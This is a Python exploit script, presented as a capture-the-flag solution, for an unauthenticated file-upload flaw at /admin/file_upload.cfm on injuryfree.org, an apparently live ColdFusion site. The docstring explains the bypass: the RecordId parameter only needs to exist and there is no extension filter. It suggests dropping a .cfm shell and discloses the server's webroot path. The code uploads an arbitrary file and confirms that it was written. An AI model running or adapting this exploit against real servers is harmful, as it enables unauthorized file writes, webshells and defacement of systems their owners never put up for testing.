#!/usr/bin/env python3
"""
Lazy Admin 2  (Web, 350pts)  -- injuryfree.org (Adobe ColdFusion on IIS/Plesk)

GATED->WRITE: /admin/file_upload.cfm is an UNAUTHENTICATED arbitrary file upload.
  - multipart field `filename` = your file (name + bytes + type)
  - form field `folder`  = target dir under webroot ("" = httpdocs root)
  - query param `RecordId` must merely EXIST or the page throws
    `RECORDID is undefined` at file_upload.cfm:22 -- but that error renders
    AFTER the write, so the file is created regardless.
  - NO extension / content-type filter -> drop yourteam.html (or a .cfm shell).
Webroot leaked by the same error: C:\inetpub\vhosts\injuryfree.org\httpdocs\

Flow for the CTF: upload yourteam.html, then DM the URL to @ctfticket_bot;
the admin visits it and points get awarded (Lazy Admin 1 = XSS + DM admin).

Usage: python3 lazy-admin-2.py [BASE] [local_html] [remote_name]
"""
import sys, requests, urllib3
urllib3.disable_warnings()

BASE   = sys.argv[1] if len(sys.argv) > 1 else "https://injuryfree.org"
LOCAL  = sys.argv[2] if len(sys.argv) > 2 else "my_page.html"
REMOTE = sys.argv[3] if len(sys.argv) > 3 else "myteam.html"

html = open(LOCAL, "rb").read()
s = requests.Session(); s.verify = False

r = s.post(f"{BASE}/admin/file_upload.cfm",
           params={"RecordId": "x"},                 # just needs to be defined
           data={"folder": "", "submit": "upload file"},
           files={"filename": (REMOTE, html, "text/html")},
           timeout=30)
print("upload:", r.status_code)

chk = s.get(f"{BASE}/{REMOTE}", timeout=15)
ok = chk.ok and html[:40] in chk.content
print("verify:", chk.status_code, f"{BASE}/{REMOTE}", "->", "OK" if ok else "CHECK MANUALLY")
